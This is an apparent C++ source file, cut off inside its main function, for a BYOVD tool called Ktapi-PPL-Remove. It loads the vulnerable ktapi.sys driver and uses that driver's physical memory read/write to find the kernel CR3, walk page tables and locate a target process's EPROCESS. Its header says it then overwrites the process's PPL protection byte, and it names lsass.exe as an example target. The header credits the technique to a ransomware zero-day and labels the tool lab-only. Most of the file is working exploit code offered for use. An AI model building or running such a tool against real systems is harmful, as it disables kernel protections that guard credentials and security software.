/*
 * -----------------------------------------------------------
 * Ktapi-PPL-Remove
 *
 * C++ user-mode BYOVD research tool that removes/changes the PPL protection
 * byte (_EPROCESS.Protection / PsProtection) of a target process using
 * ktapi.sys (Kontron) arbitrary physical memory read/write.
 *
 * Educational / authorized lab use only.
 *
 * Reference:
 *   E:\CETP_tools\BYOVD-main\BYOVD-main\Ktapi-Killer
 *   (BlackSnufkin/BYOVD — Ktapi-Killer, reproduction of The Gentlemen
 *    ransomware ktapi.sys zero-day BYOVD technique)
 *
 * ktapi.sys interface used:
 *   Device : \\.\ktapi
 *   IOCTL 0x82007000 : map arbitrary physical address -> user VA
 *                      input: { u32 interface_type=0xFFFFFFFF, u32 bus_number=0,
 *                               u64 bus_address, u32 address_space=0, u32 view_size }
 *                      output: first 8 bytes = mapped user VA
 *   IOCTL 0x82007100 : unmap view (input: u64 user VA)
 *
 * Flow (Eneio64PPL approach adapted to ktapi.sys physical R/W):
 *   1. Load ktapi.sys service (or use --attach if already loaded) and open
 *      \\.\ktapi.
 *   2. Get ntoskrnl base via EnumDeviceDrivers (same GetNtosBase() method as
 *      Eneio64PPL; gets KASLR base directly from user mode).
 *   3. Find CR3 by scanning the Low Stub (first 1 MB physical memory) for
 *      nt!HalpLMStub (ntBase + 0x41E2E0 for 21H2, fallback 0x6A0590 for
 *      24H2) and reading CR3 at LowStub + 0x30.
 *   4. Leak target KTHREAD via NtQuerySystemInformation(SystemHandleInformation)
 *      matching PID and ObjectTypeIndex 8 (Thread) — Eneio64PPL technique.
 *   5. Read EPROCESS pointer at KTHREAD + 0x220, compute EPROCESS + 0x87A
 *      (PsProtection), translate via page-table walk and write the new
 *      protection byte (default 0x00).
 *   6. Read back the byte to verify, flush cache, close device, clean service.
 *
 * Build note:
 *   Uses C headers + Windows API only (no C++ STL headers) so the
 *   Release-OLLVM build with Clang 16 / OLLVM 16 remains compatible with
 *   VS 2026 MSVC STL headers.
 * -----------------------------------------------------------
 */

#define WIN32_LEAN_AND_MEAN
#pragma warning(disable: 4005)
#include <windows.h>
#include <winternl.h>
#include <ntstatus.h>
#include <psapi.h>
#include <tlhelp32.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>

#pragma comment(lib, "Psapi.lib")

// ============================================================================
// Configuration
// ============================================================================

static constexpr const char* kServiceName = "KtapiPPL";
static constexpr const char* kDriverFileName = "ktapi.sys";
static constexpr const char* kDevicePath = "\\\\.\\ktapi";

static constexpr DWORD kKtapiMapIoctl = 0x82007000;
static constexpr DWORD kKtapiUnmapIoctl = 0x82007100;

// KUSER_SHARED_DATA fixed user-mode mapping (mapped into every process).
static constexpr uint64_t kKuserSharedData = 0xFFFFF78000000000ULL;

// Page-table physical address masks.
static constexpr uint64_t kPhysMask4K = 0x000FFFFFFFFFF000ULL;
static constexpr uint64_t kPhysMask2M = 0x000FFFFFFFE00000ULL;
static constexpr uint64_t kPhysMask1G = 0x000FFFFFC0000000ULL;

// ktapi.sys map input (24 bytes).
struct KTAPI_MAP_INPUT
{
    uint32_t interfaceType; // 0xFFFFFFFF -> HAL returns bus address unchanged
    uint32_t busNumber;
    uint64_t busAddress;    // physical address
    uint32_t addressSpace;
    uint32_t viewSize;      // bytes to map
};
static_assert(sizeof(KTAPI_MAP_INPUT) == 24, "ktapi map input layout");

// ============================================================================
// Global service state
// ============================================================================
static SC_HANDLE g_scm = nullptr;
static SC_HANDLE g_svc = nullptr;
static BOOL g_serviceCreated = FALSE;

// ============================================================================
// Small helpers
// ============================================================================

static bool IsKernelPointer(uint64_t value)
{
    return (value >> 48) == 0xFFFFULL;
}

// ============================================================================
// ktapi.sys physical memory access wrapper
//
// Mirrors the Rust Ktapi structure:
//   - map_phys_raw: map physical range via IOCTL 0x82007000
//   - unmap_raw:    unmap via IOCTL 0x82007100
//   - read_phys:    cached 64 KB read window (fallback: page-sized view)
//   - write_phys:   flush cache, map page range, copy, unmap
// ============================================================================
class KtapiDevice
{
public:
    HANDLE device = INVALID_HANDLE_VALUE;
    uint8_t* cacheVa = nullptr;
    uint64_t cacheBase = 0;
    uint32_t cacheSize = 0;

    ~KtapiDevice()
    {
        Close();
    }

    bool Open()
    {
        device = CreateFileA(
            kDevicePath,
            GENERIC_READ | GENERIC_WRITE,
            FILE_SHARE_READ | FILE_SHARE_WRITE,
            nullptr,
            OPEN_EXISTING,
            FILE_ATTRIBUTE_NORMAL,
            nullptr);
        return device != INVALID_HANDLE_VALUE;
    }

    void Close()
    {
        if (device != INVALID_HANDLE_VALUE)
        {
            FlushCache();
            CloseHandle(device);
            device = INVALID_HANDLE_VALUE;
        }
    }

    void FlushCache()
    {
        if (cacheVa != nullptr)
        {
            UnmapRaw(cacheVa);
            cacheVa = nullptr;
            cacheBase = 0;
            cacheSize = 0;
        }
    }

    bool MapRaw(uint64_t physAddr, uint32_t size, uint8_t** outVa)
    {
        *outVa = nullptr;

        KTAPI_MAP_INPUT input;
        ZeroMemory(&input, sizeof(input));
        input.interfaceType = 0xFFFFFFFFu;
        input.busNumber = 0;
        input.busAddress = physAddr;
        input.addressSpace = 0;
        input.viewSize = size;

        uint64_t output[3] = { 0, 0, 0 }; // 24-byte output buffer
        DWORD bytesReturned = 0;

        if (!DeviceIoControl(
                device,
                kKtapiMapIoctl,
                &input,
                sizeof(input),
                output,
                sizeof(output),
                &bytesReturned,
                nullptr))
        {
            return false;
        }

        if (output[0] == 0)
        {
            return false;
        }

        *outVa = (uint8_t*)output[0];
        return true;
    }

    void UnmapRaw(uint8_t* va)
    {
        if (va == nullptr)
        {
            return;
        }

        uint64_t ptr = (uint64_t)va;
        DWORD bytesReturned = 0;
        DeviceIoControl(
            device,
            kKtapiUnmapIoctl,
            &ptr,
            sizeof(ptr),
            nullptr,
            0,
            &bytesReturned,
            nullptr);
    }

    bool MapPhysExclusive(uint64_t physAddr, uint32_t size, uint8_t** outVa)
    {
        FlushCache();
        return MapRaw(physAddr, size, outVa);
    }

    bool ReadPhys(uint64_t addr, void* buffer, size_t len)
    {
        if (len == 0)
        {
            return true;
        }

        const uint64_t page = addr & ~0xFFFULL;
        const size_t off = (size_t)(addr & 0xFFFULL);

        if (cacheVa != nullptr)
        {
            if (page >= cacheBase && addr + len <= cacheBase + cacheSize)
            {
                memcpy(buffer, cacheVa + (addr - cacheBase), len);
                return true;
            }
            UnmapRaw(cacheVa);
            cacheVa = nullptr;
        }

        const uint64_t windowBase = page & ~0xFFFFULL;
        const uint32_t windowSize = 0x10000u;

        uint8_t* va = nullptr;
        if (MapRaw(windowBase, windowSize, &va))
        {
            memcpy(buffer, va + (addr - windowBase), len);
            cacheVa = va;
            cacheBase = windowBase;
            cacheSize = windowSize;
            return true;
        }

        // Fallback: map only the page range needed.
        const uint32_t size = (uint32_t)((off + len + 0xFFF) & ~0xFFFULL);
        if (!MapRaw(page, size, &va))
        {
            return false;
        }
        memcpy(buffer, va + off, len);
        UnmapRaw(va);
        return true;
    }

    bool WritePhys(uint64_t addr, const void* buffer, size_t len)
    {
        if (len == 0)
        {
            return true;
        }

        FlushCache();

        const uint64_t page = addr & ~0xFFFULL;
        const size_t off = (size_t)(addr & 0xFFFULL);
        const uint32_t size = (uint32_t)((off + len + 0xFFF) & ~0xFFFULL);

        uint8_t* va = nullptr;
        if (!MapRaw(page, size, &va))
        {
            return false;
        }

        memcpy(va + off, buffer, len);
        UnmapRaw(va);
        return true;
    }

    bool ReadPhysU64(uint64_t addr, uint64_t* value)
    {
        return ReadPhys(addr, value, sizeof(*value));
    }

    bool ReadPhysU32(uint64_t addr, uint32_t* value)
    {
        return ReadPhys(addr, value, sizeof(*value));
    }

    // Software page-table walk for a virtual address.
    bool VirtToPhys(uint64_t cr3, uint64_t va, uint64_t* outPa)
    {
        uint64_t entry = 0;

        uint64_t table = cr3 & kPhysMask4K;
        if (!ReadPhysU64(table + ((va >> 39) & 0x1FF) * 8, &entry) || (entry & 1) == 0)
        {
            return false;
        }

        table = entry & kPhysMask4K;
        if (!ReadPhysU64(table + ((va >> 30) & 0x1FF) * 8, &entry) || (entry & 1) == 0)
        {
            return false;
        }
        if (entry & 0x80)
        {
            *outPa = (entry & kPhysMask1G) + (va & 0x3FFFFFFFULL);
            return true;
        }

        table = entry & kPhysMask4K;
        if (!ReadPhysU64(table + ((va >> 21) & 0x1FF) * 8, &entry) || (entry & 1) == 0)
        {
            return false;
        }
        if (entry & 0x80)
        {
            *outPa = (entry & kPhysMask2M) + (va & 0x1FFFFFULL);
            return true;
        }

        table = entry & kPhysMask4K;
        if (!ReadPhysU64(table + ((va >> 12) & 0x1FF) * 8, &entry) || (entry & 1) == 0)
        {
            return false;
        }

        *outPa = (entry & kPhysMask4K) + (va & 0xFFFULL);
        return true;
    }

    bool VRead(uint64_t cr3, uint64_t va, void* buffer, size_t len)
    {
        uint64_t pa = 0;
        if (!VirtToPhys(cr3, va, &pa))
        {
            return false;
        }
        return ReadPhys(pa, buffer, len);
    }

    bool VReadU32(uint64_t cr3, uint64_t va, uint32_t* value)
    {
        return VRead(cr3, va, value, sizeof(*value));
    }

    bool VReadU64(uint64_t cr3, uint64_t va, uint64_t* value)
    {
        return VRead(cr3, va, value, sizeof(*value));
    }

    bool VWrite(uint64_t cr3, uint64_t va, const void* buffer, size_t len)
    {
        uint64_t pa = 0;
        if (!VirtToPhys(cr3, va, &pa))
        {
            return false;
        }
        return WritePhys(pa, buffer, len);
    }
};

// ============================================================================
// CR3 discovery (ported from Ktapi-Killer Rust source)
//
// Every process has KUSER_SHARED_DATA mapped at 0xFFFFF78000000000. We scan
// physical memory for a page that looks like a PML4 mapping that address,
// contains a self-referencing entry, and maps KUSER_SHARED_DATA where
// NtMajorVersion == 10.
// ============================================================================
static bool FindKernelCr3(KtapiDevice& kt, uint64_t* outCr3)
{
    const uint64_t kusdIndex = ((kKuserSharedData >> 39) & 0x1FF) * 8;
    const uint64_t kRegionSize = 0x100000ULL;

    uint64_t candidates[1024];
    size_t candidateCount = 0;

    printf("[*] Searching for kernel CR3 in low physical memory...\n");

    for (uint64_t regionBase = 0; regionBase < 0x4000000ULL; regionBase += kRegionSize)
    {
        uint8_t* va = nullptr;
        if (!kt.MapPhysExclusive(regionBase, (uint32_t)kRegionSize, &va))
        {
            continue;
        }

        for (size_t pageOff = 0; pageOff < (size_t)kRegionSize; pageOff += 0x1000)
        {
            const size_t off = pageOff + (size_t)kusdIndex;
            if (off + 8 > (size_t)kRegionSize)
            {
                continue;
            }

            uint64_t pml4e = 0;
            memcpy(&pml4e, va + off, sizeof(pml4e));

            if ((pml4e & 1) == 0)
            {
                continue;
            }
            if ((pml4e & kPhysMask4K) > 0x800000000ULL)
            {
                continue;
            }

            const uint64_t pagePa = regionBase + (uint64_t)pageOff;
            const uint64_t pfn = pagePa >> 12;

            for (size_t e = 0; e < 512; ++e)
            {
                const size_t eo = pageOff + e * 8;
                if (eo + 8 > (size_t)kRegionSize)
                {
                    break;
                }

                uint64_t entry = 0;
                memcpy(&entry, va + eo, sizeof(entry));

                if ((entry & 1) != 0 && ((entry & kPhysMask4K) >> 12) == pfn)
                {
                    if (candidateCount < (sizeof(candidates) / sizeof(candidates[0])))
                    {
                        candidates[candidateCount++] = pagePa;
                    }
                    break;
                }
            }
        }

        kt.UnmapRaw(va);
    }

    for (size_t i = 0; i < candidateCount; ++i)
    {
        const uint64_t cr3 = candidates[i];
        uint64_t pa = 0;

        if (!kt.VirtToPhys(cr3, kKuserSharedData, &pa))
        {
            continue;
        }

        uint32_t major = 0;
        if (kt.ReadPhysU32(pa + 0x26C, &major) && major == 10)
        {
            *outCr3 = cr3;
            return true;
        }
    }

    return false;
}

// ============================================================================
// PE export resolution via virtual reads
// ============================================================================
static bool KernelExportVa(
    KtapiDevice& kt,
    uint64_t cr3,
    uint64_t base,
    const char* target,
    uint64_t* outVa)
{
    uint8_t hdr[0x1000];
    if (!kt.VRead(cr3, base, hdr, sizeof(hdr)))
    {
        return false;
    }
    if (hdr[0] != 'M' || hdr[1] != 'Z')
    {
        return false;
    }

    uint32_t lfanew = 0;
    memcpy(&lfanew, hdr + 0x3C, sizeof(lfanew));
    if ((size_t)lfanew + 0x90 > sizeof(hdr))
    {
        return false;
    }
    if (memcmp(hdr + lfanew, "PE\0\0", 4) != 0)
    {
        return false;
    }

    uint32_t expRva = 0;
    uint32_t expSize = 0;
    memcpy(&expRva, hdr + lfanew + 0x88, sizeof(expRva));
    memcpy(&expSize, hdr + lfanew + 0x8C, sizeof(expSize));
    if (expRva == 0)
    {
        return false;
    }

    uint8_t exp[40];
    if (!kt.VRead(cr3, base + expRva, exp, sizeof(exp)))
    {
        return false;
    }

    uint32_t nFuncs = 0, nNames = 0, addrTbl = 0, nameTbl = 0, ordTbl = 0;
    memcpy(&nFuncs, exp + 20, sizeof(nFuncs));
    memcpy(&nNames, exp + 24, sizeof(nNames));
    memcpy(&addrTbl, exp + 28, sizeof(addrTbl));
    memcpy(&nameTbl, exp + 32, sizeof(nameTbl));
    memcpy(&ordTbl, exp + 36, sizeof(ordTbl));

    if (nNames == 0 || nFuncs == 0)
    {
        return false;
    }

    uint32_t lo = 0;
    uint32_t hi = nNames;

    while (lo < hi)
    {
        const uint32_t mid = lo + (hi - lo) / 2;

        uint32_t nameRva = 0;
        if (!kt.VReadU32(cr3, base + nameTbl + (uint64_t)mid * 4, &nameRva))
        {
            return false;
        }

        char nameBuf[65];
        ZeroMemory(nameBuf, sizeof(nameBuf));
        if (!kt.VRead(cr3, base + nameRva, nameBuf, 64))
        {
            return false;
        }

        const int cmp = strcmp(nameBuf, target);

        if (cmp == 0)
        {
            uint16_t ord = 0;
            if (!kt.VRead(cr3, base + ordTbl + (uint64_t)mid * 2, &ord, sizeof(ord)))
            {
                return false;
            }

            uint32_t rva = 0;
            if (!kt.VReadU32(cr3, base + addrTbl + (uint64_t)ord * 4, &rva))
            {
                return false;
            }

            if (rva >= expRva && rva < expRva + expSize)
            {
                return false; // Forwarded export; not expected for kernel exports.
            }

            *outVa = base + rva;
            return true;
        }

        if (cmp < 0)
        {
            lo = mid + 1;
        }
        else
        {
            hi = mid;
        }
    }

    return false;
}

// ============================================================================
// Find ntoskrnl base (ported from Ktapi-Killer Rust source)
// ============================================================================
static bool FindNtoskrnlBase(KtapiDevice& kt, uint64_t cr3, uint64_t* outBase)
{
    // Try KdDebuggerDataBlock pointer from KUSER_SHARED_DATA.
    uint64_t kdBlock = 0;
    if (kt.VReadU64(cr3, kKuserSharedData + 0x278, &kdBlock) && IsKernelPointer(kdBlock))
    {
        uint64_t base = 0;
        if (kt.VReadU64(cr3, kdBlock + 0x18, &base) && IsKernelPointer(base))
        {
            uint8_t hdr[2];
            if (kt.VRead(cr3, base, hdr, sizeof(hdr)) && hdr[0] == 'M' && hdr[1] == 'Z')
            {
                *outBase = base;
                return true;
            }
        }
    }

    // Fallback: scan the kernel image range in 2 MB steps for a PE that
    // exports PsInitialSystemProcess.
    for (uint64_t addr = 0xFFFFF80000000000ULL; addr < 0xFFFFF81000000000ULL; addr += 0x200000ULL)
    {
        uint64_t pa = 0;
        if (!kt.VirtToPhys(cr3, addr, &pa))
        {
            continue;
        }

        uint8_t pe[0x200];
        if (!kt.ReadPhys(pa, pe, sizeof(pe)))
        {
            continue;
        }
        if (pe[0] != 'M' || pe[1] != 'Z')
        {
            continue;
        }

        uint32_t lfanew = 0;
        memcpy(&lfanew, pe + 0x3C, sizeof(lfanew));
        if ((size_t)lfanew + 0x54 > sizeof(pe) || memcmp(pe + lfanew, "PE\0\0", 4) != 0)
        {
            continue;
        }

        uint32_t imageSize = 0;
        memcpy(&imageSize, pe + lfanew + 0x50, sizeof(imageSize));
        if (imageSize < 0x1000000)
        {
            continue;
        }

        uint64_t dummy = 0;
        if (KernelExportVa(kt, cr3, addr, "PsInitialSystemProcess", &dummy))
        {
            *outBase = addr;
            return true;
        }
    }

    return false;
}

// ============================================================================
// Find target process EPROCESS by walking ActiveProcessLinks
// (same PID/link offset self-discovery technique as Ktapi-Killer)
// ============================================================================
static bool FindTargetEprocess(
    KtapiDevice& kt,
    uint64_t cr3,
    uint64_t ntBase,
    DWORD targetPid,
    uint64_t* outEprocess)
{
    uint64_t pspVa = 0;
    if (!KernelExportVa(kt, cr3, ntBase, "PsInitialSystemProcess", &pspVa))
    {
        printf("[-] Could not resolve PsInitialSystemProcess\n");
        return false;
    }

    uint64_t systemEprocess = 0;
    if (!kt.VReadU64(cr3, pspVa, &systemEprocess) || !IsKernelPointer(systemEprocess))
    {
        printf("[-] Could not read System EPROCESS pointer\n");
        return false;
    }

    uint8_t sysBuf[0x900];
    if (!kt.VRead(cr3, systemEprocess, sysBuf, sizeof(sysBuf)))
    {
        printf("[-] Could not read System EPROCESS\n");
        return false;
    }

    // Find UniqueProcessId offset by locating PID 4 in the System EPROCESS,
    // then ActiveProcessLinks is immediately after it.
    for (size_t pidOff = 0x100; pidOff < 0x800; pidOff += 8)
    {
        uint64_t pidVal = 0;
        memcpy(&pidVal, sysBuf + pidOff, sizeof(pidVal));
        if (pidVal != 4)
        {
            continue;
        }

        const size_t linksOff = pidOff + 8;
        if (linksOff + 8 > sizeof(sysBuf))
        {
            continue;
        }

        uint64_t flink = 0;
        memcpy(&flink, sysBuf + linksOff, sizeof(flink));
        if (!IsKernelPointer(flink))
        {
            continue;
        }

        const uint64_t nextEp = flink - (uint64_t)linksOff;
        uint64_t nextPid = 0;
        if (!kt.VReadU64(cr3, nextEp + (uint64_t)pidOff, &nextPid))
        {
            continue;
        }
        if (nextPid == 0 || nextPid > 0x100000)
        {
            continue;
        }

        uint64_t ep = systemEprocess;
        for (int step = 0; step < 8192; ++step)
        {
            uint64_t pid = 0;
            if (kt.VReadU64(cr3, ep + (uint64_t)pidOff, &pid) && pid == targetPid)
            {
                *outEprocess = ep;
                return true;
            }

            uint64_t nextLink = 0;
            if (!kt.VReadU64(cr3, ep + (uint64_t)linksOff, &nextLink) || !IsKernelPointer(nextLink))
            {
                break;
            }

            ep = nextLink - (uint64_t)linksOff;
            if (ep == systemEprocess)
            {
                break;
            }
        }
    }

    return false;
}

// ============================================================================
// Eneio64PPL-style helpers adapted to ktapi.sys physical R/W
// ============================================================================

// Offsets used by the course Eneio64PPL project.
static constexpr uint64_t kHalpLmStubOffset21H2 = 0x0041E2E0ULL; // Windows 11 21H2
static constexpr uint64_t kHalpLmStubOffset24H2 = 0x006A0590ULL; // Windows 11 24H2
static constexpr uint64_t kEprocessOffsetFromKthread = 0x220ULL; // KTHREAD->Process (21H2)

// NtQuerySystemInformation(SystemHandleInformation) handle entry layout
// (x64): ProcessId at +0, ObjectTypeIndex at +4, Object pointer at +8.
struct SYSTEM_HANDLE_ENTRY_X64
{
    ULONG ProcessId;
    UCHAR ObjectTypeIndex;
    UCHAR Flags;
    USHORT Handle;
    PVOID Object;
    ACCESS_MASK GrantedAccess;
    ULONG Pad;
};
static_assert(sizeof(SYSTEM_HANDLE_ENTRY_X64) == 24, "x64 handle entry layout");

typedef NTSTATUS(WINAPI* NtQuerySystemInformationFn)(
    ULONG SystemInformationClass,
    PVOID SystemInformation,
    ULONG SystemInformationLength,
    PULONG ReturnLength);

static constexpr ULONG kSystemHandleInformationClass = 16;
static constexpr ULONG kThreadObjectTypeIndex = 8;

// Eneio64PPL GetNtosBase(): EnumDeviceDrivers returns ntoskrnl.exe first.
static uint64_t GetNtosBaseFromEnumDeviceDrivers()
{
    LPVOID drivers[1024];
    DWORD needed = 0;

    if (EnumDeviceDrivers(drivers, sizeof(drivers), &needed) && needed >= sizeof(LPVOID))
    {
        return (uint64_t)drivers[0];
    }
    return 0;
}

// Eneio64PPL-style CR3 discovery: scan first 1 MB physical memory for the
// nt!HalpLMStub pointer; CR3 is at LowStub + 0x30.
// Tries the 21H2 offset first, then the 24H2 offset.
static bool FindCr3ViaLowStub(
    KtapiDevice& kt,
    uint64_t ntBase,
    uint64_t* outCr3,
    uint64_t* outUsedOffset,
    uint64_t* outHalpStubPhysical)
{
    const uint64_t offsets[] = { kHalpLmStubOffset21H2, kHalpLmStubOffset24H2 };

    for (size_t i = 0; i < sizeof(offsets) / sizeof(offsets[0]); ++i)
    {
        const uint64_t offset = offsets[i];
        const uint64_t halpLmStub = ntBase + offset;
        printf("[*] Searching Low Stub for nt!HalpLMStub (offset 0x%llx) = 0x%llx\n",
               (unsigned long long)offset, (unsigned long long)halpLmStub);

        for (uint64_t off = 0; off + 8 <= 0x100000ULL; off += 8)
        {
            uint64_t value = 0;
            if (!kt.ReadPhysU64(off, &value))
            {
                break;
            }

            if (value == halpLmStub)
            {
                uint64_t cr3 = 0;
                if (!kt.ReadPhysU64(off + 0x30, &cr3))
                {
                    printf("[-] Found Low Stub at 0x%llx but failed to read CR3\n",
                           (unsigned long long)off);
                    return false;
                }

                *outCr3 = cr3 & kPhysMask4K;
                *outUsedOffset = offset;
                *outHalpStubPhysical = off;
                return true;
            }
        }
    }

    return false;
}

// Eneio64PPL-style KTHREAD leak from SystemHandleInformation.
static uint64_t LeakKthreadFromPid(NtQuerySystemInformationFn querySystemInformation, DWORD targetPid)
{
    ULONG size = 0x10000;
    ULONG returnLength = 0;
    BYTE* buffer = nullptr;
    NTSTATUS status = STATUS_INFO_LENGTH_MISMATCH;

    printf("[*] Leaking KTHREAD object for PID %lu...\n", (unsigned long)targetPid);

    do
    {
        free(buffer);
        buffer = nullptr;

        size *= 2;
        if (size > 0x10000000)
        {
            printf("[-] Handle buffer too large\n");
            return 0;
        }

        buffer = (BYTE*)malloc(size);
        if (buffer == nullptr)
        {
            printf("[-] malloc failed\n");
            return 0;
        }

        status = querySystemInformation(
            kSystemHandleInformationClass,
            buffer,
            size,
            &returnLength);

    } while (status == STATUS_INFO_LENGTH_MISMATCH);

    if (status < 0)
    {
        printf("[-] NtQuerySystemInformation failed: 0x%08X\n", (unsigned)status);
        free(buffer);
        return 0;
    }

    const ULONG handleCount = *(ULONG*)buffer;
    const SYSTEM_HANDLE_ENTRY_X64* entries =
        (const SYSTEM_HANDLE_ENTRY_X64*)(buffer + 8);

    printf("[+] Retrieved %lu handles\n", (unsigned long)handleCount);

    for (ULONG i = 0; i < handleCount; ++i)
    {
        const SYSTEM_HANDLE_ENTRY_X64& entry = entries[i];
        if (entry.ProcessId == targetPid &&
            entry.ObjectTypeIndex == kThreadObjectTypeIndex &&
            entry.Object != nullptr)
        {
            const uint64_t kthread = (uint64_t)entry.Object;
            free(buffer);
            return kthread;
        }
    }

    free(buffer);
    return 0;
}

// ============================================================================
// Process/OS helpers
// ============================================================================
static DWORD FindPidByName(const char* processName)
{
    const HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE)
    {
        return 0;
    }

    DWORD foundPid = 0;
    PROCESSENTRY32 pe;
    ZeroMemory(&pe, sizeof(pe));
    pe.dwSize = sizeof(pe);

    if (Process32First(snapshot, &pe))
    {
        do
        {
            if (_stricmp(pe.szExeFile, processName) == 0)
            {
                foundPid = pe.th32ProcessID;
                break;
            }
        } while (Process32Next(snapshot, &pe));
    }

    CloseHandle(snapshot);
    return foundPid;
}

static DWORD GetWindowsBuildNumber()
{
    typedef LONG(WINAPI* RtlGetVersionFn)(OSVERSIONINFOEXW*);
    RtlGetVersionFn fn = (RtlGetVersionFn)GetProcAddress(
        GetModuleHandleA("ntdll.dll"),
        "RtlGetVersion");

    if (fn == nullptr)
    {
        return 0;
    }

    OSVERSIONINFOEXW osv;
    ZeroMemory(&osv, sizeof(osv));
    osv.dwOSVersionInfoSize = sizeof(osv);
    if (fn(&osv) != 0)
    {
        return 0;
    }
    return osv.dwBuildNumber;
}

// Default _EPROCESS.Protection offset (same active value as course Eneio64PPL:
// PSPROTECTION_OFFSET_21H2 = 0x87A). For 24H2 or other builds pass -o <hex>
// (Eneio64PPL source notes 0x5FA for 24H2 as a commented alternative).
static uint64_t DefaultProtectionOffset(DWORD build)
{
    (void)build;
    return 0x87AULL;
}

// ============================================================================
// ktapi.sys driver service management
// ============================================================================
static bool StartKtapiService(const char* sysPath)
{
    g_scm = OpenSCManagerA(nullptr, nullptr, SC_MANAGER_CONNECT | SC_MANAGER_CREATE_SERVICE);
    if (g_scm == nullptr)
    {
        printf("[-] OpenSCManager failed: %lu (run elevated as Administrator)\n", GetLastError());
        return false;
    }

    g_svc = CreateServiceA(
        g_scm,
        kServiceName,
        kServiceName,
        SERVICE_START | SERVICE_STOP | SERVICE_QUERY_STATUS | DELETE,
        SERVICE_KERNEL_DRIVER,
        SERVICE_DEMAND_START,
        SERVICE_ERROR_NORMAL,
        sysPath,
        nullptr, nullptr, nullptr, nullptr, nullptr);

    if (g_svc == nullptr)
    {
        const DWORD err = GetLastError();
        if (err == ERROR_SERVICE_EXISTS)
        {
            printf("[*] Service '%s' already exists, opening...\n", kServiceName);
            g_svc = OpenServiceA(g_scm, kServiceName,
                                 SERVICE_START | SERVICE_STOP | SERVICE_QUERY_STATUS | DELETE);
            if (g_svc == nullptr)
            {
                printf("[-] OpenService failed: %lu\n", GetLastError());
                return false;
            }
        }
        else
        {
            printf("[-] CreateService failed: %lu\n", err);
            return false;
        }
    }
    else
    {
        g_serviceCreated = TRUE;
        printf("[+] Service '%s' created\n", kServiceName);
    }

    if (!StartServiceA(g_svc, 0, nullptr))
    {
        const DWORD err = GetLastError();
        if (err == ERROR_SERVICE_ALREADY_RUNNING)
        {
            printf("[*] ktapi driver already running\n");
        }
        else
        {
            printf("[-] StartService failed: %lu\n", err);
            printf("[!] If error 183: another ktapi.sys copy may already be loaded (fixed device name)\n");
            return false;
        }
    }
    else
    {
        printf("[+] ktapi driver started\n");
    }

    return true;
}

static void CleanupKtapiService()
{
    if (g_svc != nullptr)
    {
        SERVICE_STATUS status;
        if (ControlService(g_svc, SERVICE_CONTROL_STOP, &status))
        {
            printf("[*] ktapi driver stop requested\n");
        }
        else
        {
            const DWORD err = GetLastError();
            if (err != ERROR_SERVICE_NOT_ACTIVE)
            {
                printf("[!] ControlService failed: %lu\n", err);
            }
        }

        if (g_serviceCreated)
        {
            if (DeleteService(g_svc))
            {
                printf("[*] Service deleted\n");
            }
            else
            {
                printf("[!] DeleteService failed: %lu\n", GetLastError());
            }
        }

        CloseServiceHandle(g_svc);
        g_svc = nullptr;
    }

    if (g_scm != nullptr)
    {
        CloseServiceHandle(g_scm);
        g_scm = nullptr;
    }
}

static bool GetExeDirectory(char* dir, size_t dirSize)
{
    char path[MAX_PATH];
    const DWORD len = GetModuleFileNameA(nullptr, path, MAX_PATH);
    if (len == 0 || len >= MAX_PATH)
    {
        return false;
    }

    char* slash = strrchr(path, '\\');
    if (slash == nullptr)
    {
        return false;
    }

    if (slash == path + 2 && path[1] == ':')
    {
        slash[1] = '\0';
    }
    else
    {
        *slash = '\0';
    }

    return strncpy_s(dir, dirSize, path, _TRUNCATE) == 0;
}

static void PrintUsage(const char* exeName)
{
    printf("Usage: %s -p <pid> [-v <hex_protection>] [-o <hex_offset>] [--attach]\n", exeName);
    printf("       %s -n <process.exe> [-v <hex_protection>] [-o <hex_offset>] [--attach]\n", exeName);
    printf("\n");
    printf("Removes/changes the PPL protection byte of a process using ktapi.sys.\n");
    printf("  -p <pid>          Target process ID\n");
    printf("  -n <name>         Target process name (first matching PID; e.g. lsass.exe)\n");
    printf("  -v <hex>          New Protection byte value (default 0x00 = no protection)\n");
    printf("  -o <hex>          _EPROCESS.Protection offset override\n");
    printf("                    (default: 0x87A, same as Eneio64PPL 21H2; use 0x5FA for 24H2 if needed)\n");
    printf("  --attach          ktapi.sys is already loaded; skip service create/start/stop\n");
    printf("  -h, --help        Show this help\n");
    printf("\n");
    printf("ktapi.sys must be next to this EXE (or already loaded with --attach).\n");
}

// ============================================================================
// Entry point
// ============================================================================
int main(int argc, char* argv[])
{
    DWORD targetPid = 0;
    const char* targetName = nullptr;
    unsigned char protectionValue = 0x00;
    uint64_t protectionOffset = 0;
    bool offsetSpecified = false;
    bool attachMode = false;

    for (int i = 1; i < argc; ++i)
    {
        if ((_stricmp(argv[i], "-p") == 0 || _stricmp(argv[i], "--pid") == 0) && i + 1 < argc)
        {
            targetPid = (DWORD)strtoul(argv[++i], nullptr, 0);
        }
        else if ((_stricmp(argv[i], "-n") == 0 || _stricmp(argv[i], "--name") == 0) && i + 1 < argc)
        {
            targetName = argv[++i];
        }
        else if ((_stricmp(argv[i], "-v") == 0 || _stricmp(argv[i], "--value") == 0) && i + 1 < argc)
        {
            protectionValue = (unsigned char)strtoul(argv[++i], nullptr, 16);
        }
        else if ((_stricmp(argv[i], "-o") == 0 || _stricmp(argv[i], "--offset") == 0) && i + 1 < argc)
        {
            protectionOffset = (uint64_t)strtoull(argv[++i], nullptr, 16);
            offsetSpecified = true;
        }
        else if (_stricmp(argv[i], "--attach") == 0 || _stricmp(argv[i], "-a") == 0)
        {
            attachMode = true;
        }
        else if (_stricmp(argv[i], "-h") == 0 || _stricmp(argv[i], "--help") == 0)
        {
            PrintUsage(argv[0]);
            return 0;
        }
    }

    if (targetPid == 0 && targetName != nullptr)
    {
        targetPid = FindPidByName(targetName);
        if (targetPid == 0)
        {
            printf("[-] Process '%s' not found\n", targetName);
            return 1;
        }
        printf("[*] %s -> PID %lu\n", targetName, (unsigned long)targetPid);
    }

    if (targetPid == 0 || targetPid == 4)
    {
        printf("[-] Provide a valid target with -p <pid> or -n <process.exe> (not PID 0/4)\n");
        PrintUsage(argv[0]);
        return 1;
    }

    const DWORD build = GetWindowsBuildNumber();
    if (!offsetSpecified)
    {
        protectionOffset = DefaultProtectionOffset(build);
    }

    printf("[*] Ktapi-PPL-Remove (ktapi.sys physical R/W)\n");
